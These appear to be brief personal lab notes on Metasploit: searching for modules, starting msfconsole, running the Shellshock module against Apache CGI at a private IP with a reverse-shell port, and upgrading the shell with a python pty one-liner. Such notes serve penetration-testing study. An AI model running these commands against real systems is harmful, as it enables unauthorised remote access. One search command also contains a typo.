

##Searching Metasploit
````
find /usr/share/metasploit-framework/modules "cgi" | grep "apache" | gerep "cgi"
# OR after you've started the framework
search cve:2018-12613

````

## Starting Framework

````
msfconsole
````
## Exploiting

## Choosing an exploit

````
use exploit/multi/http/apache_mod_cgi_bash_env_exec
````

## Changing Options & Starting Exploit

````
# To show module and payload options
options

# How to set those options
set rhosts 10.0.5.23
set targeturi /cgi-bin/status
set lport 443

# starting exploit
exploit
````

For a more intercative shell
````
# Enter shell
shell

# better shell
python -c 'import pty; pty.spawn("/bin/bash")' 
# or
python3 -c 'import pty; pty.spawn("/bin/bash")' 
````

## Reflection

Worlds easier than doing it manually